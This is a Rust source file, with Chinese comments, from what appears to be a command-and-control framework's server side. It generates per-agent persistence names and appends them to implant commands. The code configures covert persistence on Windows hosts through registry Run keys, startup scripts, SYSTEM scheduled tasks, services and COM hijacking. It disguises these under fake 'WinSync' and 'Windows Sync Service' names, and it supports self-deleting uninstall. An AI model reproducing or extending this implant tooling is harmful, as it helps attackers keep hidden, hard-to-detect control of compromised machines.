//! master 侧持久化名称 spec：按 agent_id 生成稳定后缀，并追加到命令载荷尾部。
//!
//! 安装、单独移除与 3010 卸载都从同一个 agent_id 推导，因此不需要把名称
//! 额外存进数据库；只要 agent 记录还在，卸载就能还原同一套名称。

use red_cell_common::demon::DemonCommand;

/// 名称 spec 的 TLV 魔数（与 agent 侧 `parse_persist_names` 共用）。
const PERSIST_SPEC_MAGIC: &[u8; 4] = b"PSP1";
/// 当前 spec 版本号。
const PERSIST_SPEC_VERSION: u8 = 1;
/// 3000 持久化命令的方法号最小值（注册表 Run 键）。
const PERSIST_METHOD_MIN: u32 = 1;
/// 3000 持久化命令的方法号最大值（COM 劫持）。
const PERSIST_METHOD_MAX: u32 = 7;
/// 3000 安装操作码。
const PERSIST_OP_INSTALL: u32 = 0;
/// 3000 移除操作码。
const PERSIST_OP_REMOVE: u32 = 1;
/// 3000 固定头：`[method u32][op u32]`。
const PERSIST_HEADER_BYTES: usize = 8;
/// 3010 固定头：`[flags u32][delay_seconds u32]`。
const UNINSTALL_HEADER_BYTES: usize = 8;
/// 3010 flags 字段长度。
const UNINSTALL_FLAGS_BYTES: usize = 4;
/// 3010 缺省 flags：清持久化 + 删自身 + 回包后退出。
const DEFAULT_UNINSTALL_FLAGS: u32 = 0b111;
/// 3010 缺省自删除延迟，单位：秒。
const DEFAULT_DELETE_DELAY_SECONDS: u32 = 3;

/// TLV tag：注册表 Run 值名。
const TAG_RUN_VALUE: u8 = 1;
/// TLV tag：启动目录脚本文件名。
const TAG_STARTUP_FILE: u8 = 2;
/// TLV tag：PowerShell profile 标记。
const TAG_PS_MARKER: u8 = 3;
/// TLV tag：当前用户计划任务名。
const TAG_TASK_USER: u8 = 4;
/// TLV tag：SYSTEM 计划任务名。
const TAG_TASK_SYSTEM: u8 = 5;
/// TLV tag：服务短名。
const TAG_SERVICE_NAME: u8 = 6;
/// TLV tag：服务显示名。
const TAG_SERVICE_DISPLAY: u8 = 7;
/// TLV tag：`%LOCALAPPDATA%` 下的数据目录名。
const TAG_DATA_DIR: u8 = 8;
/// TLV tag：历史 `.sct` 清理文件名。
const TAG_SCT_NAME: u8 = 9;
/// TLV tag：COM stub DLL 文件名。
const TAG_STUB_DLL_NAME: u8 = 10;
/// TLV tag：COM stub INI 文件名。
const TAG_STUB_INI_NAME: u8 = 11;
/// TLV tag：COM 劫持 CLSID。
const TAG_COM_CLSID: u8 = 12;

/// com-stub DLL 内部硬编码读取的 INI 文件名；改这里必须同步重编 DLL。
const COM_STUB_INI_NAME: &str = "com_stub.ini";
/// com-stub DLL 内部硬编码的劫持目标；改这里必须同步重编 DLL。
const COM_HIJACK_CLSID: &str = "{42aedc87-2188-41fd-b9a3-0c966feabec1}";
/// FNV-1a 64 位初始值。
const FNV_OFFSET_BASIS: u64 = 0xcbf2_9ce4_8422_2325;
/// FNV-1a 64 位质数。
const FNV_PRIME: u64 = 0x0000_0100_0000_01b3;
/// 后缀十六进制位数（8 位 = 32 位）。
const SUFFIX_HEX_DIGITS: usize = 8;

/// 为指定 agent 生成名称 spec 的 TLV 字节；相同 agent_id 始终得到相同名称。
pub(super) fn persist_spec_for_agent(agent_id: u32) -> Vec<u8> {
    let suffix = suffix_for_agent(agent_id);
    let fields = [
        (TAG_RUN_VALUE, format!("WinSync-{suffix}")),
        (TAG_STARTUP_FILE, format!("WinSync-{suffix}.cmd")),
        (TAG_PS_MARKER, format!("# win-sync:managed:{suffix}")),
        (TAG_TASK_USER, format!("WinSync-{suffix}")),
        (TAG_TASK_SYSTEM, format!("WinSyncSystem-{suffix}")),
        (TAG_SERVICE_NAME, format!("WinSync-{suffix}")),
        (TAG_SERVICE_DISPLAY, format!("Windows Sync Service {suffix}")),
        (TAG_DATA_DIR, format!("WinSync-{suffix}")),
        (TAG_SCT_NAME, format!("WinSync-{suffix}.sct")),
        (TAG_STUB_DLL_NAME, format!("winstub-{suffix}.dll")),
        // INI 名与 CLSID 是 com-stub DLL 内部固定值，当前不能随机化。
        (TAG_STUB_INI_NAME, COM_STUB_INI_NAME.to_owned()),
        (TAG_COM_CLSID, COM_HIJACK_CLSID.to_owned()),
    ];

    let mut spec = Vec::new();
    spec.extend_from_slice(PERSIST_SPEC_MAGIC);
    spec.push(PERSIST_SPEC_VERSION);
    for (tag, value) in fields {
        let bytes = value.as_bytes();
        let len = u16::try_from(bytes.len()).unwrap_or(u16::MAX);
        let bytes = &bytes[..usize::from(len)];
        spec.push(tag);
        spec.extend_from_slice(&len.to_le_bytes());
        spec.extend_from_slice(bytes);
    }
    spec
}

/// 在 Specter 的 3000/3010 载荷尾部追加 `[len u32 LE][spec]`。
///
/// 3000 只处理合法 method/op 且长度足够的载荷；3010 会把缺失的固定头补成
/// 语义等价的默认值，避免 spec 落到偏移 8 之前导致不是合法 TLV。
pub(super) fn append_persist_names_if_needed(
    agent_id: u32,
    command_id: u32,
    payload: Vec<u8>,
) -> Vec<u8> {
    let is_persist = command_id == u32::from(DemonCommand::CommandPersist);
    let is_uninstall = command_id == u32::from(DemonCommand::CommandUninstall);
    if !is_persist && !is_uninstall {
        return payload;
    }

    let mut payload = payload;
    if is_persist {
        if payload.len() < PERSIST_HEADER_BYTES {
            return payload;
        }
        let method = u32::from_le_bytes([payload[0], payload[1], payload[2], payload[3]]);
        let op = u32::from_le_bytes([payload[4], payload[5], payload[6], payload[7]]);
        if !(PERSIST_METHOD_MIN..=PERSIST_METHOD_MAX).contains(&method)
            || (op != PERSIST_OP_INSTALL && op != PERSIST_OP_REMOVE)
        {
            return payload;
        }
        if op == PERSIST_OP_REMOVE && payload.len() > PERSIST_HEADER_BYTES {
            // 3010 同理：旧载荷尾部不能有未知字段，否则 spec 不在约定偏移上。
            payload.truncate(PERSIST_HEADER_BYTES);
        }
    } else {
        payload = normalize_uninstall_header(payload);
    }

    let spec = persist_spec_for_agent(agent_id);
    payload.extend_from_slice(&(spec.len() as u32).to_le_bytes());
    payload.extend_from_slice(&spec);
    payload
}

/// 把 3010 载荷规范成恰好 8 字节的固定头，保留旧版截断载荷的默认语义。
fn normalize_uninstall_header(mut payload: Vec<u8>) -> Vec<u8> {
    if payload.len() >= UNINSTALL_HEADER_BYTES {
        payload.truncate(UNINSTALL_HEADER_BYTES);
        return payload;
    }
    let flags = if payload.len() >= UNINSTALL_FLAGS_BYTES {
        u32::from_le_bytes([payload[0], payload[1], payload[2], payload[3]])
    } else {
        DEFAULT_UNINSTALL_FLAGS
    };
    let mut header = Vec::with_capacity(UNINSTALL_HEADER_BYTES);
    header.extend_from_slice(&flags.to_le_bytes());
    header.extend_from_slice(&DEFAULT_DELETE_DELAY_SECONDS.to_le_bytes());
    header
}

/// 从 agent_id 推导 8 位十六进制后缀；只用于区分同一次部署里的不同 agent。
fn suffix_for_agent(agent_id: u32) -> String {
    let mut hash = FNV_OFFSET_BASIS;
    for byte in agent_id.to_le_bytes() {
        hash ^= u64::from(byte);
        hash = hash.wrapping_mul(FNV_PRIME);
    }
    format!("{:0width$x}", hash as u32, width = SUFFIX_HEX_DIGITS)
}

#[cfg(test)]
mod tests {
    use std::collections::HashMap;

    use super::*;

    /// 解出 spec 的 TLV 字段，顺便校验长度边界。
    fn decode_spec(spec: &[u8]) -> HashMap<u8, String> {
        assert_eq!(&spec[..4], PERSIST_SPEC_MAGIC);
        assert_eq!(spec[4], PERSIST_SPEC_VERSION);
        let mut offset = 5;
        let mut fields = HashMap::new();
        while offset + 3 <= spec.len() {
            let tag = spec[offset];
            let len = usize::from(u16::from_le_bytes([spec[offset + 1], spec[offset + 2]]));
            offset += 3;
            let text = std::str::from_utf8(&spec[offset..offset + len]).expect("utf8 value");
            fields.insert(tag, text.to_owned());
            offset += len;
        }
        assert_eq!(offset, spec.len(), "spec 不应有尾部残字节");
        fields
    }

    /// 构造 `[method][op][cmd_len][command]` 安装载荷。
    fn install_payload(method: u32, op: u32, command: &str) -> Vec<u8> {
        let mut payload = Vec::new();
        payload.extend_from_slice(&method.to_le_bytes());
        payload.extend_from_slice(&op.to_le_bytes());
        if op == PERSIST_OP_INSTALL {
            payload.extend_from_slice(&(command.len() as u32).to_le_bytes());
            payload.extend_from_slice(command.as_bytes());
        }
        payload
    }

    #[test]
    fn spec_is_stable_for_agent_and_contains_all_fields() {
        let spec = persist_spec_for_agent(0x1234_5678);
        let fields = decode_spec(&spec);
        assert_eq!(fields.len(), 12);
        assert!(fields[&TAG_RUN_VALUE].ends_with(&suffix_for_agent(0x1234_5678)));
        assert!(fields[&TAG_STARTUP_FILE].ends_with(".cmd"));
        assert!(fields[&TAG_PS_MARKER].starts_with("# win-sync:managed:"));
        assert!(fields[&TAG_TASK_SYSTEM].starts_with("WinSyncSystem-"));
        assert!(fields[&TAG_SERVICE_DISPLAY].starts_with("Windows Sync Service "));
        assert!(fields[&TAG_SCT_NAME].ends_with(".sct"));
        assert!(fields[&TAG_STUB_DLL_NAME].ends_with(".dll"));
        assert_eq!(fields[&TAG_STUB_INI_NAME], COM_STUB_INI_NAME);
        assert_eq!(fields[&TAG_COM_CLSID], COM_HIJACK_CLSID);
        assert_eq!(spec, persist_spec_for_agent(0x1234_5678));
    }

    #[test]
    fn spec_suffix_differs_between_agents() {
        assert_ne!(persist_spec_for_agent(1), persist_spec_for_agent(2));
    }

    #[test]
    fn install_spec_is_appended_after_command() {
        let payload = install_payload(6, PERSIST_OP_INSTALL, r"C:\Payload.exe");
        let appended = append_persist_names_if_needed(
            0xABCD,
            u32::from(DemonCommand::CommandPersist),
            payload,
        );
        let mut offset = 8;
        let cmd_len = u32::from_le_bytes(appended[offset..offset + 4].try_into().unwrap()) as usize;
        offset += 4 + cmd_len;
        let spec_len =
            u32::from_le_bytes(appended[offset..offset + 4].try_into().unwrap()) as usize;
        offset += 4;
        let fields = decode_spec(&appended[offset..offset + spec_len]);
        assert_eq!(offset + spec_len, appended.len());
        assert_eq!(fields[&TAG_SERVICE_NAME], format!("WinSync-{}", suffix_for_agent(0xABCD)));
    }

    #[test]
    fn remove_spec_is_appended_at_offset_eight() {
        let payload = install_payload(1, PERSIST_OP_REMOVE, "");
        let appended = append_persist_names_if_needed(
            0xABCD,
            u32::from(DemonCommand::CommandPersist),
            payload,
        );
        let spec_len = u32::from_le_bytes(appended[8..12].try_into().unwrap()) as usize;
        assert_eq!(12 + spec_len, appended.len());
        decode_spec(&appended[12..]);
    }

    #[test]
    fn uninstall_header_is_normalized_before_spec() {
        for payload in
            [Vec::new(), 1u32.to_le_bytes().to_vec(), install_payload(7, 3, "")[..7].to_vec()]
        {
            let appended = append_persist_names_if_needed(
                0xABCD,
                u32::from(DemonCommand::CommandUninstall),
                payload.clone(),
            );
            assert!(appended.len() > UNINSTALL_HEADER_BYTES);
            assert_eq!(appended[4..8], DEFAULT_DELETE_DELAY_SECONDS.to_le_bytes());
            if payload.len() < UNINSTALL_FLAGS_BYTES {
                assert_eq!(appended[..4], DEFAULT_UNINSTALL_FLAGS.to_le_bytes());
            }
            let spec_len = u32::from_le_bytes(appended[8..12].try_into().unwrap()) as usize;
            assert_eq!(12 + spec_len, appended.len());
            decode_spec(&appended[12..]);
        }
    }

    #[test]
    fn other_commands_are_untouched() {
        let payload = vec![1, 2, 3, 4];
        assert_eq!(
            append_persist_names_if_needed(
                1,
                u32::from(DemonCommand::CommandProc),
                payload.clone()
            ),
            payload
        );
    }
}
